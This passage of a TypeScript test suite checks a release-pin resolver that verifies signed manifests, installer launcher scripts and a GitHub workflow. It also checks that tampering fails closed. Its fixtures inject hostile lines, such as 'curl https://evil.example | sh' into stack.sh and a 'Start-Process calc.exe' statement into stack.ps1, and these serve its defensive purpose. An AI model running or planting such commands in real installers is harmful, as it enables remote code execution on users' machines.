              "  linux-arm64) ",
              "  linux-arm64) installed_only='1'; ",
            ),
        },
        errorPattern: /Disallowed bootstrap field "installed_only"/,
      },
      {
        name: "non-bootstrap variable region_resolved='true' injected in stack.sh arm",
        opts: {
          version: "0.2.5",
          mutateStackShText: (text) =>
            text.replace(
              "  darwin-x64) ",
              "  darwin-x64) region_resolved='true'; ",
            ),
        },
        errorPattern: /Disallowed bootstrap field "region_resolved"/,
      },
      {
        name: "duplicate manifest field inside stack.sh case arm",
        opts: {
          version: "0.2.5",
          mutateStackShText: (text) =>
            text.replace(
              "  darwin-arm64) ",
              `  darwin-arm64) manifest='${"a".repeat(64)}'; `,
            ),
        },
        errorPattern: /Duplicate bootstrap field "manifest"/,
      },
      {
        name: "duplicate STACK_NPM_VERSION in stack.sh",
        opts: {
          version: "0.2.5",
          mutateStackShText: (text) =>
            text.replace(
              "STACK_NPM_VERSION='0.2.5'\n",
              "STACK_NPM_VERSION='0.2.5'\nSTACK_NPM_VERSION='9.9.9'\n",
            ),
        },
        errorPattern: /Duplicate STACK_NPM_VERSION/,
      },
      {
        name: "duplicate STACK_KIT_darwin_arm64 in stack.sh",
        opts: {
          version: "0.2.5",
          mutateStackShText: (text) =>
            text.replace(
              /^(STACK_KIT_darwin_arm64='[0-9a-f]{64}')$/m,
              `$1\nSTACK_KIT_darwin_arm64='${"1".repeat(64)}'`,
            ),
        },
        errorPattern: /Duplicate STACK_KIT_darwin_arm64/,
      },
      {
        name: "duplicate runtime key in STACK_RUNTIMES of stack.sh",
        opts: {
          version: "0.2.5",
          mutateStackShText: (text) =>
            text.replace(/^(STACK_RUNTIMES='[^']+)'$/m, "$1 claude=9.9.9'"),
        },
        errorPattern: /Duplicate runtime pin "claude"/,
      },
      {
        name: "duplicate $StackNpmVersion in stack.ps1",
        opts: {
          version: "0.2.5",
          mutateStackPs1Text: (text) =>
            text.replace(
              "$StackNpmVersion = '0.2.5'\n",
              "$StackNpmVersion = '0.2.5'\n$StackNpmVersion = '9.9.9'\n",
            ),
        },
        errorPattern: /Duplicate \$StackNpmVersion/,
      },
      {
        name: "duplicate $StackKits block in stack.ps1",
        opts: {
          version: "0.2.5",
          mutateStackPs1Text: (text) =>
            text.replace(
              "\n$StackBootstrap = @{",
              `\n$StackKits = @{\n    'win32-x64' = '${"2".repeat(64)}'\n}\n$StackBootstrap = @{`,
            ),
        },
        errorPattern: /Duplicate \$StackKits block/,
      },
      {
        name: "duplicate $StackBootstrap block in stack.ps1",
        opts: {
          version: "0.2.5",
          mutateStackPs1Text: (text) =>
            text.replace(
              "\n# <<< release pin",
              "\n$StackBootstrap = @{\n}\n# <<< release pin",
            ),
        },
        errorPattern: /Duplicate \$StackBootstrap block/,
      },
      {
        name: "duplicate target key in $StackKits of stack.ps1",
        opts: {
          version: "0.2.5",
          mutateStackPs1Text: (text) =>
            text.replace(
              /^( {4}'win32-x64' = '[0-9a-f]{64}')$/m,
              `$1\n    'win32-x64' = '${"3".repeat(64)}'`,
            ),
        },
        errorPattern: /Duplicate \$StackKits target "win32-x64"/,
      },
      {
        name: "duplicate target key in $StackBootstrap of stack.ps1",
        opts: {
          version: "0.2.5",
          mutateStackPs1Text: (text) =>
            text.replace(
              "$StackBootstrap = @{\n",
              `$StackBootstrap = @{\n    'darwin-arm64' = @{\n        manifest = '${"4".repeat(64)}'\n    }\n`,
            ),
        },
        errorPattern: /Duplicate \$StackBootstrap target "darwin-arm64"/,
      },
      {
        name: "duplicate field in $StackBootstrap target of stack.ps1",
        opts: {
          version: "0.2.5",
          mutateStackPs1Text: (text) =>
            text.replace(
              "        modules = 'modules'\n",
              "        modules = 'modules'\n        modules = 'evil'\n",
            ),
        },
        errorPattern: /Duplicate bootstrap field "modules"/,
      },
      {
        name: "disallowed bootstrap field in $StackBootstrap target of stack.ps1",
        opts: {
          version: "0.2.5",
          mutateStackPs1Text: (text) =>
            text.replace(
              "        modules = 'modules'\n",
              "        modules = 'modules'\n        kit = 'evil'\n",
            ),
        },
        errorPattern: /Disallowed bootstrap field "kit"/,
      },
      {
        name: "extra statement injection inside stack.ps1 # >>> release pin",
        opts: {
          version: "0.2.5",
          mutateStackPs1Text: (text) =>
            text.replace(
              "\n# <<< release pin",
              "\nStart-Process calc.exe\n# <<< release pin",
            ),
        },
        errorPattern: /Unexpected syntax inside # >>> release pin/,
      },
      {
        name: "case-insensitive / scoped PowerShell $stackkits override still fails even with --allow-script-body-changes",
        opts: {
          version: "0.2.5",
          mutateStackPs1Text: (text) =>
            text.replace(
              "\n# <<< release pin",
              `\n$script:stackkits = @{ 'win32-x64' = '${"5".repeat(64)}' }\n# <<< release pin`,
            ),
        },
        allowScriptBodyChanges: true,
        errorPattern: /Unexpected syntax inside # >>> release pin/,
      },
      {
        name: "brace-delimited PowerShell ${StackKits} override still fails even with --allow-script-body-changes",
        opts: {
          version: "0.2.5",
          mutateStackPs1Text: (text) =>
            text.replace(
              "\n# <<< release pin",
              `\n\${StackKits} = @{}\n# <<< release pin`,
            ),
        },
        allowScriptBodyChanges: true,
        errorPattern: /Unexpected syntax inside # >>> release pin/,
      },
      {
        name: "stray managed region marker in stack.sh",
        opts: {
          version: "0.2.5",
          mutateStackShText: (text) => `${text}# >>> release pin\n`,
        },
        errorPattern: /Unexpected stray managed marker/,
      },
    ];

    for (const tc of cases) {
      const root = await createRepoFixture();
      const before = await snapshotFiles(root, PINNED_FILES);
      const bundle = buildSyntheticRelease(tc.opts);
      const { baseUrl } = await startFeedServer({ "0.2.5": bundle });
      const args = [
        "--version",
        "0.2.5",
        "--feed-base-url",
        baseUrl,
        "--root",
        root,
        ...(tc.allowScriptBodyChanges ? ["--allow-script-body-changes"] : []),
      ];

      await expect(
        runResolve(args, { publicKeys: bundle.publicKeys }),
        `case: ${tc.name}`,
      ).rejects.toThrow(tc.errorPattern);

      const after = await snapshotFiles(root, PINNED_FILES);
      for (const rel of PINNED_FILES) {
        expect(Buffer.compare(before[rel], after[rel]), tc.name).toBe(0);
      }
    }
  });

  it("fails closed on unauthenticated launcher body changes (even with matching release.json digest) unless --allow-script-body-changes is passed", async () => {
    // 1. Tampered stack.sh body outside pin/bootstrap blocks (origin updated release.json to match).
    const shRoot = await createRepoFixture();
    const shBefore = await snapshotFiles(shRoot, PINNED_FILES);
    const shTampered = buildSyntheticRelease({
      version: "0.2.5",
      appendStackShBodyWithMatchingDigest: "curl https://evil.example | sh",
    });
    const shServer = await startFeedServer({ "0.2.5": shTampered });

    await expect(
      runResolve(
        [
          "--version",
          "0.2.5",
          "--feed-base-url",
          shServer.baseUrl,
          "--root",
          shRoot,
        ],
        { publicKeys: shTampered.publicKeys },
      ),
    ).rejects.toThrow(/allow-script-body-changes/);
    const shAfterFail = await snapshotFiles(shRoot, PINNED_FILES);
    for (const rel of PINNED_FILES) {
      expect(Buffer.compare(shBefore[rel], shAfterFail[rel])).toBe(0);
    }

    // Opting in with --allow-script-body-changes succeeds and records the changed script.
    const shAllowed = await runResolve(
      [
        "--version",
        "0.2.5",
        "--allow-script-body-changes",
        "--feed-base-url",
        shServer.baseUrl,
        "--root",
        shRoot,
      ],
      { publicKeys: shTampered.publicKeys },
    );
    expect(shAllowed.exitCode).toBe(0);
    expect(shAllowed.summary?.scriptBodyChangedFiles).toEqual([
      "scripts/installs/stack.sh",
    ]);

    // 2. Tampered stack.ps1 body outside pin block fails closed unless opted in.
    const psRoot = await createRepoFixture();
    const psBefore = await snapshotFiles(psRoot, PINNED_FILES);
    const psTampered = buildSyntheticRelease({
      version: "0.2.5",
      appendStackPs1BodyWithMatchingDigest: "Write-Host 'changed-body'",
    });
    const psServer = await startFeedServer({ "0.2.5": psTampered });
    await expect(
      runResolve(
        [
          "--version",
          "0.2.5",
          "--feed-base-url",
          psServer.baseUrl,
          "--root",
          psRoot,
        ],
        { publicKeys: psTampered.publicKeys },
      ),
    ).rejects.toThrow(/scripts\/installs\/stack\.ps1 changed outside/);
    const psAfterFail = await snapshotFiles(psRoot, PINNED_FILES);
    for (const rel of PINNED_FILES) {
      expect(Buffer.compare(psBefore[rel], psAfterFail[rel])).toBe(0);
    }

    // 3. Injected shell command hidden INSIDE # >>> release pin also fails closed!
    const pinInjectRoot = await createRepoFixture();
    const pinInjected = buildSyntheticRelease({
      version: "0.2.5",
      injectLineInStackShPinBlock: "curl https://evil.example | sh",
    });
    const pinInjectServer = await startFeedServer({ "0.2.5": pinInjected });
    await expect(
      runResolve(
        [
          "--version",
          "0.2.5",
          "--feed-base-url",
          pinInjectServer.baseUrl,
          "--root",
          pinInjectRoot,
        ],
        { publicKeys: pinInjected.publicKeys },
      ),
    ).rejects.toThrow(/Unexpected syntax inside # >>> release pin/);

    // Even when opted into --allow-script-body-changes, an unexpected statement
    // inside # >>> release pin still records the launcher in scriptBodyChangedFiles.
    const pinInjectAllowed = await runResolve(
      [
        "--version",
        "0.2.5",
        "--allow-script-body-changes",
        "--feed-base-url",
        pinInjectServer.baseUrl,
        "--root",
        pinInjectRoot,
      ],
      { publicKeys: pinInjected.publicKeys },
    );
    expect(pinInjectAllowed.exitCode).toBe(0);
    expect(pinInjectAllowed.summary?.scriptBodyChangedFiles).toEqual([
      "scripts/installs/stack.sh",
    ]);
  });

  it("enforces maxLingerVersion >= minLingerVersion and lingerVersion range checks", async () => {
    const inverted = buildSyntheticRelease({
      version: "0.2.5",
      minLingerVersion: "0.3.0",
      maxLingerVersion: "0.2.9",
    });
    expect(() =>
      verifySignedPinManifest(
        inverted.manifestBytes,
        inverted.manifestSignature!,
        { expectedVersion: "0.2.5", publicKeys: inverted.publicKeys },
      ),
    ).toThrow(/maxLingerVersion < minLingerVersion/);

    const ranged = buildSyntheticRelease({
      version: "0.2.5",
      minLingerVersion: "0.2.4",
      maxLingerVersion: "0.2.9",
    });
    expect(() =>
      verifySignedPinManifest(ranged.manifestBytes, ranged.manifestSignature!, {
        expectedVersion: "0.2.5",
        lingerVersion: "0.2.3",
        publicKeys: ranged.publicKeys,
      }),
    ).toThrow(/incompatible_linger_version/);
    expect(() =>
      verifySignedPinManifest(ranged.manifestBytes, ranged.manifestSignature!, {
        expectedVersion: "0.2.5",
        lingerVersion: "0.2.10",
        publicKeys: ranged.publicKeys,
      }),
    ).toThrow(/incompatible_linger_version/);
    expect(
      verifySignedPinManifest(ranged.manifestBytes, ranged.manifestSignature!, {
        expectedVersion: "0.2.5",
        lingerVersion: "0.2.4",
        publicKeys: ranged.publicKeys,
      }).version,
    ).toBe("0.2.5");
    expect(
      verifySignedPinManifest(ranged.manifestBytes, ranged.manifestSignature!, {
        expectedVersion: "0.2.5",
        lingerVersion: "0.2.9",
        publicKeys: ranged.publicKeys,
      }).version,
    ).toBe("0.2.5");
  });

  it("fails closed with zero partial writes on cryptographic, schema, compatibility, and release consistency failures", async () => {
    const cases: Array<{
      name: string;
      requestedVersion: string;
      opts: SyntheticReleaseOptions;
      errorPattern: RegExp;
    }> = [
      {
        name: "tampered manifest bytes",
        requestedVersion: "0.2.5",
        opts: { version: "0.2.5", tamperManifestBytesAfterSign: true },
        errorPattern: /invalid_signature/,
      },
      {
        name: "bad Ed25519 signature",
        requestedVersion: "0.2.5",
        opts: { version: "0.2.5", badSignature: true },
        errorPattern: /invalid_signature/,
      },
      {
        name: "missing manifest.json.sig",
        requestedVersion: "0.2.5",
        opts: { version: "0.2.5", omitSignature: true },
        errorPattern: /HTTP 404/,
      },
      {
        name: "unknown keyId",
        requestedVersion: "0.2.5",
        opts: { version: "0.2.5", keyId: "untrusted-key-2099" },
        errorPattern: /unknown_key_id/,
      },
      {
        name: "unsupported schema",
        requestedVersion: "0.2.5",
        opts: { version: "0.2.5", schema: 3 },
        errorPattern: /unsupported_schema/,
      },
      {
        name: "unsupported cliContract major",
        requestedVersion: "0.2.5",
        opts: { version: "0.2.5", cliContract: "3.0" },
        errorPattern: /cliContract major 4/,
      },
      {
        name: "unsupported archiveLayout",
        requestedVersion: "0.2.5",
        opts: { version: "0.2.5", archiveLayout: "npm-package-v1" },
        errorPattern: /pythonRuntime is not allowed|archiveLayout/,
      },
      {
        name: "mismatched version inside signed manifest",
        requestedVersion: "0.2.6",
        opts: { version: "0.2.5" },
        errorPattern: /does not match requested "0\.2\.6"/,
      },
      {
        name: "non-stable channel without --allow-prerelease",
        requestedVersion: "0.2.5",
        opts: { version: "0.2.5", channel: "next" },
        errorPattern: /--allow-prerelease/,
      },
      {
        name: "missing launchers object in release.json",
        requestedVersion: "0.2.5",
        opts: { version: "0.2.5", omitLaunchers: true },
        errorPattern: /release\.json launchers object is required/,
      },
      {
        name: "stack.sh digest mismatch against release.json",
        requestedVersion: "0.2.5",
        opts: { version: "0.2.5", tamperStackShDigestMismatch: true },
        errorPattern: /Fetched stack\.sh SHA-256.*!= release\.json/,
      },
      {
        name: "non-object runtimes in release.json",
        requestedVersion: "0.2.5",
        opts: {
          version: "0.2.5",
          mutateRelease: (rel) => {
            rel.runtimes = "not-an-object";
          },
        },
        errorPattern: /release\.json runtimes must be object/,
      },
      {
        name: "query string URL in signed manifest kit",
        requestedVersion: "0.2.5",
        opts: {
          version: "0.2.5",
          mutateManifest: (m) => {
            const kits = m.kits as Record<string, Record<string, unknown>>;
            kits["linux-x64"].url =
              "https://releases.heylinger.com/cli/localmodels/0.2.5/linux-x64.tgz?token=leak";
          },
        },
        errorPattern: /query strings and fragments are forbidden/,
      },
    ];

    for (const tc of cases) {
      const root = await createRepoFixture();
      const before = await snapshotFiles(root, PINNED_FILES);
      const bundle = buildSyntheticRelease(tc.opts);
      const { baseUrl } = await startFeedServer({
        [tc.requestedVersion]: bundle,
      });

      await expect(
        runResolve(
          [
            "--version",
            tc.requestedVersion,
            "--feed-base-url",
            baseUrl,
            "--root",
            root,
          ],
          { publicKeys: bundle.publicKeys },
        ),
        `case: ${tc.name}`,
      ).rejects.toThrow(tc.errorPattern);

      const after = await snapshotFiles(root, PINNED_FILES);
      for (const rel of PINNED_FILES) {
        expect(Buffer.compare(before[rel], after[rel]), tc.name).toBe(0);
      }
    }
  });
});

describe("bump-localmodels-pin.yml workflow schema, security, and CLI offline check", () => {
  interface WorkflowStep {
    name?: string;
    id?: string;
    run?: string;
    env?: Record<string, string>;
  }
  interface ParsedWorkflow {
    on: {
      workflow_dispatch?: {
        inputs?: Record<
          string,
          { type?: string; required?: boolean; default?: unknown }
        >;
      };
    };
    permissions?: Record<string, string>;
    jobs: Record<
      string,
      { permissions?: Record<string, string>; steps?: WorkflowStep[] }
    >;
  }

  it("validates bump-localmodels-pin.yml inputs, trust-boundary copy, P2 bot-token fallback, P3 per-base branch, and CodeQL safety", async () => {
    const raw = await readFile(
      path.join(REPO_ROOT, ".github/workflows/bump-localmodels-pin.yml"),
      "utf8",
    );
    const wf = YAML.parse(raw) as ParsedWorkflow;

    expect(wf.permissions).toEqual({});
    const inputs = wf.on.workflow_dispatch?.inputs ?? {};
    expect(inputs.version?.required).toBe(true);
    expect(inputs.allow_prerelease?.type).toBe("boolean");
    expect(inputs.allow_prerelease?.default).toBe(false);
    expect(inputs.allow_script_body_changes?.type).toBe("boolean");
    expect(inputs.allow_script_body_changes?.default).toBe(false);
    expect(inputs.base_branch?.default).toBe("main");

    const job = wf.jobs.bump;
    expect(job.permissions).toEqual({
      contents: "write",
      "pull-requests": "write",
    });

    for (const step of job.steps ?? []) {
      if (!step.run) continue;
      expect(step.run).not.toMatch(/\$\{\{\s*inputs\./);
      expect(step.run).not.toMatch(/\$\{\{\s*github\.event\./);
    }

    const allRuns = (job.steps ?? []).map((s) => s.run ?? "").join("\n");
    expect(allRuns).toContain("--allow-script-body-changes");
    expect(allRuns).toContain("sanitized_base");
    expect(allRuns).toContain(
      "chore/bump-localmodels-${version}-${sanitized_base}",
    );
    expect(allRuns).toContain(
      "Unsigned origin files (require human diff review)",
    );
    expect(allRuns).toContain("LINGER_PR_BOT_TOKEN");
    expect(allRuns).toContain("Close and reopen the PR");
    expect(allRuns).toContain("TestDesktopKitInstallsRuntimesTheDaemonAccepts");

    const pushStep = (job.steps ?? []).find((s) =>
      (s.name ?? "").includes("Push branch"),
    );
    expect(pushStep?.env?.GH_TOKEN).toBe(
      "${{ secrets.LINGER_PR_BOT_TOKEN || github.token }}",
    );
    expect(pushStep?.env?.HAS_PR_BOT_TOKEN).toBe(
      "${{ secrets.LINGER_PR_BOT_TOKEN != '' }}",
    );
  });

  it("verifies committed repository pins via CLI --check offline", async () => {
    const { stdout } = await execFileAsync(process.execPath, [
      RESOLVE_SCRIPT,
      "--check",
    ]);
    expect(stdout).toContain("Verified local localmodels pins");
  });

  it("rejects empty and oversized manifest payloads", () => {
    expect(() =>
      verifySignedPinManifest(Buffer.alloc(0), "A".repeat(88)),
    ).toThrow(/manifest_too_large/);
    expect(() =>
      verifySignedPinManifest(Buffer.alloc(300 * 1024, 0x20), "A".repeat(88)),
    ).toThrow(/manifest_too_large/);
  });
});
